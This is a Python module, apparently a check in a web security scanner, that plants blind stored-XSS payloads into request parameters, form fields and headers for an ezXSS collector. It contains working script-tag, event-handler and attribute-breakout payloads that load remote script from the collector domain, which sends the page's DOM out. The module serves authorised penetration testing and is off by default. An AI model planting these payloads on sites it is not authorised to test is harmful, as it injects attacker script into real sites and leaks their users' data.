"""Blind / stored XSS payload planting via an ezXSS instance. Plants payloads carrying a per-point correlation token
into parameters, form fields and stored-XSS-prone headers. Execution lands in the ezXSS dashboard, not here, so this
records where it planted and the tokens as an informational result; it never raises a failure. Off unless blind_xss
is set and an ezxss_domain is configured."""
from __future__ import annotations

import secrets
from urllib.parse import quote

from ....config import env_str
from ..scan import Scan, check
from .injection import send

STORED_HEADERS = ("User-Agent", "Referer", "X-Forwarded-For", "Origin")


def token() -> str:
    return "ez" + secrets.token_hex(4)


def payloads(domain: str, tok: str) -> list[str]:
    """ezXSS-style payloads; the token rides in a trailing comment the collector exfiltrates with the DOM."""
    mark = f"<!--{tok}-->"
    loader = (f"s=document.createElement('script');s.src='//{domain}';document.body.appendChild(s)")
    return [
        f'"><script src=//{domain}></script>{mark}',
        f'<img src=x onerror="{loader}">{mark}',
        f'<svg onload="{loader}">{mark}',
        f'" onmouseover="{loader}" x="{mark}',
    ]


def value(domain: str, tok: str) -> str:
    return "".join(payloads(domain, tok))


def domain_of(s: Scan) -> str:
    return (s.p.get("ezxss_domain") or env_str("MORPHEUS_EZXSS_DOMAIN")).strip().rstrip("/")


@check("xss_stored")
def blind_xss(s: Scan) -> None:
    if not s.p.get("blind_xss"):
        s.put("xss_stored", "na", s.root, "blind XSS planting disabled")
        return
    domain = domain_of(s)
    if not domain:
        s.put("xss_stored", "na", s.root, "no ezxss_domain (set MORPHEUS_EZXSS_DOMAIN)")
        return
    planted: list[tuple[str, str]] = []
    budget = s.p["max_params"] or 30
    done: set[tuple] = set()
    for pt in sorted(s.points, key=lambda p: p["method"] != "GET"):
        for name in pt["names"]:
            if budget <= 0 or (pt["method"], pt["url"], name) in done:
                continue
            done.add((pt["method"], pt["url"], name))
            budget -= 1
            tok = token()
            r = send(s, pt, {name: quote(value(domain, tok), safe="")})
            if r.status:
                planted.append((f"{pt['method']} {pt['url']} [{name}]", tok))
    for url in [p.final_url.split("#")[0] for p, _ in s.html_pages()[:1]] or [s.origin]:
        toks = {h: token() for h in STORED_HEADERS}
        r = s.c.get(url, headers={h: value(domain, toks[h]) for h in STORED_HEADERS})
        if r.status:
            for h in STORED_HEADERS:
                planted.append((f"GET {url} [header {h}]", toks[h]))
    if not planted:
        s.put("xss_stored", "na", s.root, "no injection point to plant into")
        return
    s.put("xss_stored", "pass", s.root,
          f"Planted blind XSS payloads at {len(planted)} point(s) for ezXSS {domain}; confirm hits in the ezXSS "
          "dashboard by the correlation tokens below.",
          [("ezXSS domain", domain), ("Planted", [f"{loc} token={tok}" for loc, tok in planted][:40])])
